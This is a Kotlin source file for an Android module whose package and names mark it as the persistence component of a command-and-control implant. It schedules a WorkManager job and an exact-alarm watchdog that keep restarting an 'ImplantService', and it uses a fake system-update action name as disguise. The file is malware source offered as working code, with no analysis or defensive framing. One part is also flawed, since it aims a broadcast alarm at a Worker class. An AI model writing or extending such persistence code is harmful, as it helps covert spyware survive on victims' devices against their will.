package com.c2.implant.persist

import android.app.AlarmManager
import android.app.PendingIntent
import android.content.Context
import android.content.Intent
import android.os.Build
import androidx.work.*
import java.util.concurrent.TimeUnit

class WatchdogWorker(ctx: Context, params: WorkerParameters) :
    Worker(ctx, params) {
    override fun doWork(): Result {
        val i = android.content.Intent(applicationContext,
            com.c2.implant.ImplantService::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            applicationContext.startForegroundService(i)
        } else {
            applicationContext.startService(i)
        }
        return Result.success()
    }
}

object WorkScheduler {
    private const val WATCHDOG_ACTION = "com.system.softwareupdate.WATCHDOG"

    fun schedule(ctx: Context) {
        // 15-minute WorkManager job (survives device idle).
        val req = PeriodicWorkRequestBuilder<WatchdogWorker>(
            15, TimeUnit.MINUTES)
            .setInitialDelay(15, TimeUnit.MINUTES)
            .build()
        WorkManager.getInstance(ctx).enqueueUniquePeriodicWork(
            "implant_watchdog",
            ExistingPeriodicWorkPolicy.KEEP,
            req)

        // Exact-alarm watchdog (survives OEM battery kills better than WM).
        scheduleExactAlarm(ctx)
    }

    private fun scheduleExactAlarm(ctx: Context) {
        val am = ctx.getSystemService(Context.ALARM_SERVICE) as AlarmManager
        val intent = Intent(ctx, WatchdogWorker::class.java)
        val pi = PendingIntent.getBroadcast(
            ctx, 0, intent,
            PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
        )
        val triggerAt = System.currentTimeMillis() + 5 * 60 * 1000L
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                am.setExactAndAllowWhileIdle(
                    AlarmManager.RTC_WAKEUP, triggerAt, pi)
            } else {
                am.setExact(AlarmManager.RTC_WAKEUP, triggerAt, pi)
            }
        } catch (_: SecurityException) {
            // Exact-alarm permission not granted; WorkManager above still runs.
        } catch (_: Throwable) {
        }
    }
}